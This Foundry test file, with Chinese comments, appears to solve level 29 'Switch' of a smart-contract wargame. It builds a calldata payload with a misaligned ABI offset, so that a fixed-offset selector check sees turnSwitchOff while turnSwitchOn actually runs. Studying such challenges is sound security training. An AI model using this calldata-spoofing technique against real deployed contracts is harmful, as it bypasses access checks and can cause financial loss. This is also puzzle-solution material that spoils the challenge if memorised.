// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {SwitchFactory} from "../src/levels/SwitchFactory.sol";
import {Switch} from "../src/levels/Switch.sol";

// Level 29: Switch —— calldata 布局欺骗
// onlyOff 读固定偏移 [68:72] 的 selector，但真实 data 由 offset 字段指向（相对 calldata[4:]）
// ABI 解码：位置 = 4 + offset；length 在位置处；data 在 length 之后
// 错位构造：检查点放 offSelector，offset 指向 length=4，后面跟真正的 onSelector
contract Level29_Switch_Test is Test {
    SwitchFactory public factory;
    Switch public instance;

    function setUp() public {
        factory = new SwitchFactory();
        instance = Switch(factory.createInstance(address(0)));
        assertFalse(instance.switchOn(), "switch should start off");
    }

    function test_Solve() public {
        // [0:4] flipSwitch | [4:36] offset=96 | [36:68] 任意
        // [68:72] offSel（骗 onlyOff 检查）
        // [72:100] 填充 | [100:132] length=4 | [132:136] onSel（真实执行的 data）
        bytes memory payload = abi.encodePacked(
            Switch.flipSwitch.selector,
            uint256(96),
            uint256(0),
            Switch.turnSwitchOff.selector,
            bytes28(0),
            uint256(4),
            Switch.turnSwitchOn.selector
        );

        (bool ok,) = address(instance).call(payload);
        assertTrue(ok, "flipSwitch call failed");

        assertTrue(instance.switchOn(), "switch not turned on");
        assertTrue(
            factory.validateInstance(payable(address(instance)), address(0)),
            "level 29 not cleared"
        );
    }
}
